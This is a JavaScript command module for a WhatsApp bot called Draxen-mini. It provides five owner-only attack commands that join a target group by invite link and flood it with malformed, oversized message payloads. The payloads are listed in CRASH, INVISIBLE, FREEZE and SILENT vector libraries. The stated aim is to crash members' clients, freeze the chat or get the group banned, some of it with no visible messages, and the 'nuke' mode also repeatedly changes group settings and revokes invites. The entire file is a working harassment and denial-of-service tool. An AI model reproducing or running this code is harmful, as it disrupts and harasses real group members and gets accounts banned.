const { cmd } = require("../command");

// ᴅʀᴀxᴇɴ-ᴍɪɴɪ GC Crash / Ban Module
// 5 attack commands — owner only
// Accepts invite link or @g.us JID

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

// ─── Owner check (robust) ─────────────────────────────────────────────────
function checkOwner(conn, m) {
    const botNumber = String(conn?.user?.id || "").split(":")[0].replace(/\D/g, "");
    const senderNumber = String(m?.sender || m?.key?.participant || "").split(":")[0].replace(/\D/g, "");

    if (botNumber && senderNumber && botNumber === senderNumber) return true;

    try {
        const config = require("../config");
        const owners = [].concat(
            config?.owner || [],
            config?.owners || [],
            global?.owner || [],
            global?.owners || []
        ).map((n) => String(n).replace(/\D/g, ""));
        if (owners.includes(senderNumber)) return true;
    } catch {}

    return false;
}

// ─── Resolve invite link → JID ────────────────────────────────────────────
async function resolveJid(conn, raw) {
    raw = String(raw || "").trim();
    if (raw.endsWith("@g.us")) return raw;
    let code = "";
    if (raw.includes("chat.whatsapp.com/")) {
        code = raw.split("chat.whatsapp.com/")[1]?.split("?")[0] || "";
    } else {
        code = raw.replace(/^https?:\/\//i, "").split("?")[0].trim();
    }
    if (!code) return null;
    try {
        const r = await conn.groupAcceptInvite(code);
        const jid = String(r ?? "").trim();
        return jid.endsWith("@g.us") ? jid : null;
    } catch { return null; }
}

// ─── Check if group is dead ───────────────────────────────────────────────
async function isDead(conn, jid) {
    try {
        const meta = await conn.groupMetadata(jid);
        return !meta?.participants?.length;
    } catch (e) {
        const m = String(e?.message || "").toLowerCase();
        const c = e?.output?.statusCode ?? e?.data?.output?.statusCode;
        return (
            c === 401 || c === 403 || c === 404 ||
            m.includes("forbidden") || m.includes("not-authorized") ||
            m.includes("item-not-found") || m.includes("gone") ||
            m.includes("not found") || m.includes("not a participant")
        );
    }
}

// ─── Progress bar ─────────────────────────────────────────────────────────
function bar(done, total) {
    const pct = Math.round((done / total) * 100);
    const f = Math.round(pct / 10);
    return `${pct}% ${"█".repeat(f)}${"░".repeat(10 - f)}`;
}

// ─── Draxen-style status card ─────────────────────────────────────────────
function statusCard(kind, target, round, max, dead) {
    return [
        `╭─❖ ᴅʀᴀxᴇɴ-ᴍɪɴɪ ❖─╮`,
        ``,
        `💀 *${kind}*`,
        ``,
        `🎯 *Target:* ${target}`,
        `🔄 *Round:* ${round}/${max}`,
        `📊 *Progress:* ${bar(round, max)}`,
        `📌 *Status:* ${dead ? "✅ Group Dead" : "⏳ Running..."}`,
        ``,
        `© POWERED BY ᴅʀᴀxᴇɴ-ᴍɪɴɪ`
    ].join("\n");
}

function resultCard(kind, target, round, dead) {
    return [
        `╭─❖ ᴅʀᴀxᴇɴ-ᴍɪɴɪ ❖─╮`,
        ``,
        dead ? `✅ *GROUP BANNED*` : `⚠️ *MAX ROUNDS REACHED*`,
        ``,
        `⚔️ *Attack:* ${kind}`,
        `🎯 *Target:* ${target}`,
        `🔄 *Rounds:* ${round}`,
        ``,
        `© POWERED BY ᴅʀᴀxᴇɴ-ᴍɪɴɪ`
    ].join("\n");
}

// ══════════════════════════════════════════════════════════════════════════
// PAYLOAD LIBRARIES
// ══════════════════════════════════════════════════════════════════════════

const CRASH_VECTORS = [
    () => ({ extendedTextMessage: { text: "💀".repeat(60000), contextInfo: {} } }),

    () => ({
        interactiveMessage: {
            body: { text: "💀".repeat(40000) },
            nativeFlowMessage: {
                buttons: Array.from({ length: 200 }, () => ({
                    name: "quick_reply",
                    buttonParamsJson: JSON.stringify({
                        display_text: "💀".repeat(2000),
                        id: "x".repeat(5000)
                    })
                }))
            }
        }
    }),

    () => ({
        stickerPackMessage: {
            name: "💀".repeat(10000),
            publisher: "💀".repeat(10000),
            packId: "x".repeat(10000),
            packDescription: "💀".repeat(10000),
            stickers: Array.from({ length: 300 }, () => ({
                fileName: "💀".repeat(5000),
                emojis: ["💀"],
                isAnimated: false,
                isLottie: false
            }))
        }
    }),

    () => ({
        pollCreationMessage: {
            name: "💀".repeat(50000),
            options: Array.from({ length: 200 }, (_, i) => ({
                optionName: "💀".repeat(2000) + i
            })),
            selectableOptionsCount: 1
        }
    }),

    () => ({
        listMessage: {
            title: "💀".repeat(10000),
            description: "💀".repeat(10000),
            buttonText: "💀".repeat(5000),
            footerText: "💀".repeat(5000),
            listType: 1,
            sections: Array.from({ length: 100 }, (_, i) => ({
                title: "💀".repeat(3000) + i,
                rows: Array.from({ length: 50 }, () => ({
                    title: "💀".repeat(2000),
                    description: "💀".repeat(2000),
                    rowId: "x".repeat(2000)
                }))
            }))
        }
    }),

    () => ({
        buttonsMessage: {
            contentText: "💀".repeat(30000),
            footerText: "💀".repeat(10000),
            headerText: "💀".repeat(10000),
            buttons: Array.from({ length: 500 }, () => ({
                buttonId: "x".repeat(3000),
                buttonText: { displayText: "💀".repeat(2000) },
                type: 1
            })),
            headerType: 1
        }
    }),

    () => {
        let inner = { extendedTextMessage: { text: "💀".repeat(5000) } };
        for (let i = 0; i < 20; i++) {
            inner = {
                extendedTextMessage: {
                    text: "💀".repeat(5000),
                    contextInfo: { quotedMessage: inner }
                }
            };
        }
        return inner;
    },

    () => ({
        extendedTextMessage: {
            text: "💀".repeat(10000),
            contextInfo: {
                mentionedJid: Array.from({ length: 5000 }, (_, i) =>
                    `${10000000000 + i}@s.whatsapp.net`
                ),
                body: "💀".repeat(10000)
            }
        }
    }),

    () => ({
        contactMessage: {
            displayName: "💀".repeat(5000),
            vcard: Array.from({ length: 500 }, (_, i) =>
                `BEGIN:VCARD\nVERSION:3.0\nFN:💀${i}\nTEL:+${1000000000 + i}\nEND:VCARD\n`
            ).join("")
        }
    }),

    () => ({
        locationMessage: {
            degreesLatitude: 999999,
            degreesLongitude: 999999,
            name: "💀".repeat(30000),
            address: "💀".repeat(30000),
            url: "💀".repeat(10000),
            jpegThumbnail: Buffer.alloc(50000).toString("base64")
        }
    }),

    () => ({
        viewOnceMessageV2: {
            message: { extendedTextMessage: { text: "💀".repeat(60000) } }
        }
    }),

    () => ({
        protocolMessage: {
            type: 0,
            key: {
                remoteJid: "x@s.whatsapp.net",
                fromMe: false,
                id: "x".repeat(5000),
                participant: "x@s.whatsapp.net"
            },
            ephemeralExpiration: 999999,
            ephemeralSettingTimestamp: 999999999,
            editedMessage: { extendedTextMessage: { text: "💀".repeat(30000) } }
        }
    }),

    () => ({
        editedMessage: {
            message: { extendedTextMessage: { text: "💀".repeat(50000) } },
            contextInfo: {
                quotedMessage: {
                    extendedTextMessage: { text: "💀".repeat(10000) }
                }
            }
        }
    }),

    () => ({
        reactionMessage: {
            text: "💀".repeat(10000),
            key: {
                remoteJid: "x@s.whatsapp.net",
                fromMe: false,
                id: "x".repeat(5000)
            },
            senderTimestampMs: 1
        }
    }),

    () => ({
        templateMessage: {
            hydratedTemplate: {
                hydratedContentText: "💀".repeat(30000),
                hydratedFooterText: "💀".repeat(10000),
                hydratedButtons: Array.from({ length: 100 }, (_, i) => ({
                    index: i,
                    quickReplyButton: {
                        displayText: "💀".repeat(2000),
                        id: "x".repeat(3000)
                    }
                }))
            }
        }
    }),

    () => ({
        groupStatusMessageV2: {
            message: { extendedTextMessage: { text: "💀".repeat(60000) } }
        }
    }),

    () => ({
        ephemeralMessage: {
            message: { extendedTextMessage: { text: "💀".repeat(60000) } }
        }
    }),

    () => ({
        imageMessage: {
            url: "https://example.com/x",
            mimetype: "image/jpeg",
            caption: "💀".repeat(30000),
            fileSha256: Buffer.alloc(32).toString("base64"),
            fileLength: 999999999999,
            height: 999999,
            width: 999999,
            mediaKey: Buffer.alloc(32).toString("base64"),
            fileEncSha256: Buffer.alloc(32).toString("base64"),
            directPath: "x".repeat(5000),
            mediaKeyTimestamp: 999999999,
            jpegThumbnail: Buffer.alloc(100000).toString("base64")
        }
    }),

    () => ({
        extendedTextMessage: {
            text: "💀".repeat(30000),
            contextInfo: {
                participant: "x".repeat(5000),
                remoteJid: "x".repeat(5000),
                quotedMessage: { conversation: "💀".repeat(20000) },
                mentionedJid: Array.from({ length: 1000 }, () =>
                    "x".repeat(2000) + "@s.whatsapp.net"
                )
            }
        }
    }),

    () => ({
        requestPhoneNumberMessage: {
            text: "💀".repeat(40000),
            contextInfo: {
                mentionedJid: Array.from({ length: 500 }, (_, i) =>
                    `${10000000000 + i}@s.whatsapp.net`
                )
            }
        }
    })
];

const INVISIBLE_VECTORS = [
    () => ({
        protocolMessage: {
            type: 0,
            key: {
                remoteJid: "x@s.whatsapp.net",
                fromMe: false,
                id: "x".repeat(10000),
                participant: "x@s.whatsapp.net"
            },
            ephemeralExpiration: 2147483647,
            ephemeralSettingTimestamp: 2147483647,
            editedMessage: { extendedTextMessage: { text: "💀".repeat(60000) } }
        }
    }),

    () => ({
        reactionMessage: {
            text: "💀".repeat(30000),
            key: {
                remoteJid: "x@s.whatsapp.net",
                fromMe: false,
                id: "x".repeat(10000)
            },
            senderTimestampMs: 2147483647
        }
    }),

    () => ({
        viewOnceMessageV2: {
            message: { extendedTextMessage: { text: "💀".repeat(60000) } }
        }
    }),

    () => ({
        ephemeralMessage: {
            message: { extendedTextMessage: { text: "💀".repeat(60000) } }
        }
    }),

    () => ({
        protocolMessage: {
            type: 3,
            key: {
                remoteJid: "x@s.whatsapp.net",
                fromMe: false,
                id: "x".repeat(10000)
            },
            syncKeys: Array.from({ length: 1000 }, () => ({
                type: 1,
                keyId: "x".repeat(5000)
            }))
        }
    })
];

const FREEZE_VECTORS = [
    () => ({
        interactiveMessage: {
            body: { text: "💀".repeat(50000) },
            nativeFlowMessage: {
                buttons: Array.from({ length: 500 }, () => ({
                    name: "quick_reply",
                    buttonParamsJson: JSON.stringify({
                        display_text: "💀".repeat(3000),
                        id: "x".repeat(8000)
                    })
                }))
            },
            contextInfo: { quotedMessage: { stickerPackMessage: {} } }
        }
    }),

    () => ({
        interactiveMessage: {
            body: { text: "💀".repeat(50000) },
            nativeFlowMessage: {
                buttons: Array.from({ length: 500 }, () => ({
                    name: "single_select",
                    buttonParamsJson: JSON.stringify({
                        title: "💀".repeat(5000),
                        sections: Array.from({ length: 100 }, () => ({
                            title: "💀".repeat(2000),
                            rows: Array.from({ length: 50 }, () => ({
                                title: "💀".repeat(1000),
                                id: "x".repeat(2000)
                            }))
                        }))
                    })
                }))
            }
        }
    }),

    () => ({
        buttonsMessage: {
            contentText: "💀".repeat(50000),
            buttons: Array.from({ length: 500 }, () => ({
                buttonId: "x".repeat(5000),
                buttonText: { displayText: "💀".repeat(3000) },
                type: 1
            })),
            headerType: 1
        }
    })
];

// ─── Wave firing helper ───────────────────────────────────────────────────
async function fireWave(conn, jid, payloads, waveSize = 50, waveDelay = 30) {
    for (let i = 0; i < payloads.length; i += waveSize) {
        const slice = payloads.slice(i, i + waveSize);
        await Promise.allSettled(
            slice.map((p) => conn.relayMessage(jid, p, {}).catch(() => {}))
        );
        if (i + waveSize < payloads.length) await sleep(waveDelay);
    }
}

function buildBatch(vectors, repeatsPerVector = 1) {
    const batch = [];
    for (const v of vectors) {
        for (let i = 0; i < repeatsPerVector; i++) batch.push(v());
    }
    return batch;
}

// ══════════════════════════════════════════════════════════════════════════
// COMMAND 1 — .gccrash
// ══════════════════════════════════════════════════════════════════════════
cmd({
    pattern: "gccrash",
    alias: ["crash", "crashgc", "gcboom"],
    use: ".gccrash <group_link or JID>",
    desc: "Ultra crash — 20 vectors, ultra fast.",
    category: "owner",
    react: "💀",
    filename: __filename
}, async (conn, mek, m, { from, q, reply }) => {
    try {
        if (!checkOwner(conn, m)) return reply("❌ Owner only command.");
        if (!q) return reply("💀 Group link ya JID do!\nExample: .gccrash https://chat.whatsapp.com/XXXXX");

        const target = await resolveJid(conn, q);
        if (!target) return reply("❌ Invalid group link ya JID.");

        const ROUNDS = 50;
        let round = 0, dead = false;

        const msg = await conn.sendMessage(from, {
            text: `╭─❖ ᴅʀᴀxᴇɴ-ᴍɪɴɪ ❖─╮\n\n💀 *ULTRA CRASH*\n\n🎯 Target: ${target}\n⚡ Vectors: 20\n🔄 Rounds: ${ROUNDS}\n\n⏳ Starting...`
        }, { quoted: mek });

        while (!dead && round < ROUNDS) {
            round++;
            const batch = buildBatch(CRASH_VECTORS, 1);
            await fireWave(conn, target, batch, 50, 25);
            dead = await isDead(conn, target);

            if (msg?.key && round % 3 === 0) {
                await conn.sendMessage(from, {
                    text: statusCard("ULTRA CRASH", target, round, ROUNDS, dead),
                    edit: msg.key
                }).catch(() => {});
            }
            if (!dead) await sleep(50);
        }

        const finalText = resultCard("ULTRA CRASH", target, round, dead);
        if (msg?.key) await conn.sendMessage(from, { text: finalText, edit: msg.key }).catch(() => {});
        else reply(finalText);
    } catch (e) {
        console.error("DRAXEN GCCRASH ERROR:", e.message);
        reply(`❌ Error: ${e.message}`);
    }
});

// ══════════════════════════════════════════════════════════════════════════
// COMMAND 2 — .invc
// ══════════════════════════════════════════════════════════════════════════
cmd({
    pattern: "invc",
    alias: ["invcrash", "invisiblecrash", "stealthcrash"],
    use: ".invc <group_link or JID>",
    desc: "Invisible crash — no visible messages in chat.",
    category: "owner",
    react: "👻",
    filename: __filename
}, async (conn, mek, m, { from, q, reply }) => {
    try {
        if (!checkOwner(conn, m)) return reply("❌ Owner only command.");
        if (!q) return reply("👻 Group link ya JID do!\nExample: .invc https://chat.whatsapp.com/XXXXX");

        const target = await resolveJid(conn, q);
        if (!target) return reply("❌ Invalid group link ya JID.");

        const ROUNDS = 80;
        let round = 0, dead = false;

        const msg = await conn.sendMessage(from, {
            text: `╭─❖ ᴅʀᴀxᴇɴ-ᴍɪɴɪ ❖─╮\n\n👻 *INVISIBLE CRASH*\n\n🎯 Target: ${target}\n⚡ Vectors: 5 (protocol)\n🔄 Rounds: ${ROUNDS}\n\n⏳ Starting...`
        }, { quoted: mek });

        while (!dead && round < ROUNDS) {
            round++;
            const batch = buildBatch(INVISIBLE_VECTORS, 30);
            await fireWave(conn, target, batch, 60, 20);
            dead = await isDead(conn, target);

            if (msg?.key && round % 5 === 0) {
                await conn.sendMessage(from, {
                    text: statusCard("INVISIBLE CRASH", target, round, ROUNDS, dead),
                    edit: msg.key
                }).catch(() => {});
            }
            if (!dead) await sleep(30);
        }

        const finalText = resultCard("INVISIBLE CRASH", target, round, dead);
        if (msg?.key) await conn.sendMessage(from, { text: finalText, edit: msg.key }).catch(() => {});
        else reply(finalText);
    } catch (e) {
        console.error("DRAXEN INVC ERROR:", e.message);
        reply(`❌ Error: ${e.message}`);
    }
});

// ══════════════════════════════════════════════════════════════════════════
// COMMAND 3 — .gcfreeze
// ══════════════════════════════════════════════════════════════════════════
cmd({
    pattern: "gcfreeze",
    alias: ["freeze", "freezegc", "ice"],
    use: ".gcfreeze <group_link or JID>",
    desc: "Group freeze — interactive overflow.",
    category: "owner",
    react: "❄️",
    filename: __filename
}, async (conn, mek, m, { from, q, reply }) => {
    try {
        if (!checkOwner(conn, m)) return reply("❌ Owner only command.");
        if (!q) return reply("❄️ Group link ya JID do!\nExample: .gcfreeze https://chat.whatsapp.com/XXXXX");

        const target = await resolveJid(conn, q);
        if (!target) return reply("❌ Invalid group link ya JID.");

        const ROUNDS = 60;
        let round = 0, dead = false;

        const msg = await conn.sendMessage(from, {
            text: `╭─❖ ᴅʀᴀxᴇɴ-ᴍɪɴɪ ❖─╮\n\n❄️ *FREEZE*\n\n🎯 Target: ${target}\n⚡ Vectors: 3 (interactive)\n🔄 Rounds: ${ROUNDS}\n\n⏳ Starting...`
        }, { quoted: mek });

        while (!dead && round < ROUNDS) {
            round++;
            const batch = buildBatch(FREEZE_VECTORS, 40);
            await fireWave(conn, target, batch, 60, 25);
            dead = await isDead(conn, target);

            if (msg?.key && round % 4 === 0) {
                await conn.sendMessage(from, {
                    text: statusCard("FREEZE", target, round, ROUNDS, dead),
                    edit: msg.key
                }).catch(() => {});
            }
            if (!dead) await sleep(40);
        }

        const finalText = resultCard("FREEZE", target, round, dead);
        if (msg?.key) await conn.sendMessage(from, { text: finalText, edit: msg.key }).catch(() => {});
        else reply(finalText);
    } catch (e) {
        console.error("DRAXEN FREEZE ERROR:", e.message);
        reply(`❌ Error: ${e.message}`);
    }
});

// ══════════════════════════════════════════════════════════════════════════
// COMMAND 4 — .gcnuke
// ══════════════════════════════════════════════════════════════════════════
cmd({
    pattern: "gcnuke",
    alias: ["nuke", "ultranuke", "totalnuke"],
    use: ".gcnuke <group_link or JID>",
    desc: "Total nuke — all vectors + settings + invite.",
    category: "owner",
    react: "☢️",
    filename: __filename
}, async (conn, mek, m, { from, q, reply }) => {
    try {
        if (!checkOwner(conn, m)) return reply("❌ Owner only command.");
        if (!q) return reply("☢️ Group link ya JID do!\nExample: .gcnuke https://chat.whatsapp.com/XXXXX");

        const target = await resolveJid(conn, q);
        if (!target) return reply("❌ Invalid group link ya JID.");

        const ROUNDS = 100;
        let round = 0, dead = false;

        const msg = await conn.sendMessage(from, {
            text: `╭─❖ ᴅʀᴀxᴇɴ-ᴍɪɴɪ ❖─╮\n\n☢️ *TOTAL NUKE*\n\n🎯 Target: ${target}\n⚡ All vectors + settings + invite\n🔄 Rounds: ${ROUNDS}\n\n⏳ Starting...`
        }, { quoted: mek });

        while (!dead && round < ROUNDS) {
            round++;

            await fireWave(conn, target, buildBatch(CRASH_VECTORS, 1), 50, 20);
            await fireWave(conn, target, buildBatch(INVISIBLE_VECTORS, 20), 50, 20);
            await fireWave(conn, target, buildBatch(FREEZE_VECTORS, 20), 50, 20);

            if (round % 5 === 0) {
                for (const t of ["announcement", "not_announcement", "locked", "unlocked"]) {
                    await conn.groupSettingUpdate(target, t).catch(() => {});
                    await sleep(30);
                }
            }

            if (round % 10 === 0) {
                for (let i = 0; i < 5; i++) {
                    await conn.groupRevokeInvite(target).catch(() => {});
                    await sleep(30);
                }
            }

            dead = await isDead(conn, target);

            if (msg?.key && round % 3 === 0) {
                await conn.sendMessage(from, {
                    text: statusCard("TOTAL NUKE", target, round, ROUNDS, dead),
                    edit: msg.key
                }).catch(() => {});
            }
            if (!dead) await sleep(30);
        }

        const finalText = resultCard("TOTAL NUKE", target, round, dead);
        if (msg?.key) await conn.sendMessage(from, { text: finalText, edit: msg.key }).catch(() => {});
        else reply(finalText);
    } catch (e) {
        console.error("DRAXEN NUKE ERROR:", e.message);
        reply(`❌ Error: ${e.message}`);
    }
});

// ══════════════════════════════════════════════════════════════════════════
// COMMAND 5 — .gcsilent
// ══════════════════════════════════════════════════════════════════════════
cmd({
    pattern: "gcsilent",
    alias: ["silent", "silentcrash", "ghost"],
    use: ".gcsilent <group_link or JID>",
    desc: "Silent crash — zero visible messages.",
    category: "owner",
    react: "🕯️",
    filename: __filename
}, async (conn, mek, m, { from, q, reply }) => {
    try {
        if (!checkOwner(conn, m)) return reply("❌ Owner only command.");
        if (!q) return reply("🕯️ Group link ya JID do!\nExample: .gcsilent https://chat.whatsapp.com/XXXXX");

        const target = await resolveJid(conn, q);
        if (!target) return reply("❌ Invalid group link ya JID.");

        const ROUNDS = 120;
        let round = 0, dead = false;

        const SILENT_VECTORS = [
            () => ({
                protocolMessage: {
                    type: 0,
                    key: {
                        remoteJid: "x@s.whatsapp.net",
                        fromMe: false,
                        id: "x".repeat(10000),
                        participant: "x@s.whatsapp.net"
                    },
                    ephemeralExpiration: 2147483647,
                    ephemeralSettingTimestamp: 2147483647,
                    editedMessage: { extendedTextMessage: { text: "💀".repeat(60000) } }
                }
            }),
            () => ({
                viewOnceMessageV2: {
                    message: { extendedTextMessage: { text: "💀".repeat(60000) } }
                }
            }),
            () => ({
                reactionMessage: {
                    text: "💀".repeat(30000),
                    key: {
                        remoteJid: "x@s.whatsapp.net",
                        fromMe: false,
                        id: "x".repeat(10000)
                    },
                    senderTimestampMs: 2147483647
                }
            }),
            () => ({
                ephemeralMessage: {
                    message: { extendedTextMessage: { text: "💀".repeat(60000) } }
                }
            }),
            () => ({
                protocolMessage: {
                    type: 3,
                    key: {
                        remoteJid: "x@s.whatsapp.net",
                        fromMe: false,
                        id: "x".repeat(10000)
                    },
                    syncKeys: Array.from({ length: 1000 }, () => ({
                        type: 1,
                        keyId: "x".repeat(5000)
                    }))
                }
            })
        ];

        const msg = await conn.sendMessage(from, {
            text: `╭─❖ ᴅʀᴀxᴇɴ-ᴍɪɴɪ ❖─╮\n\n🕯️ *SILENT CRASH*\n\n🎯 Target: ${target}\n⚡ Vectors: 5 (zero visible)\n🔄 Rounds: ${ROUNDS}\n\n⏳ Starting...`
        }, { quoted: mek });

        while (!dead && round < ROUNDS) {
            round++;
            const batch = buildBatch(SILENT_VECTORS, 40);
            await fireWave(conn, target, batch, 80, 15);
            dead = await isDead(conn, target);

            if (msg?.key && round % 6 === 0) {
                await conn.sendMessage(from, {
                    text: statusCard("SILENT CRASH", target, round, ROUNDS, dead),
                    edit: msg.key
                }).catch(() => {});
            }
            if (!dead) await sleep(20);
        }

        const finalText = resultCard("SILENT CRASH", target, round, dead);
        if (msg?.key) await conn.sendMessage(from, { text: finalText, edit: msg.key }).catch(() => {});
        else reply(finalText);
    } catch (e) {
        console.error("DRAXEN SILENT ERROR:", e.message);
        reply(`❌ Error: ${e.message}`);
    }
});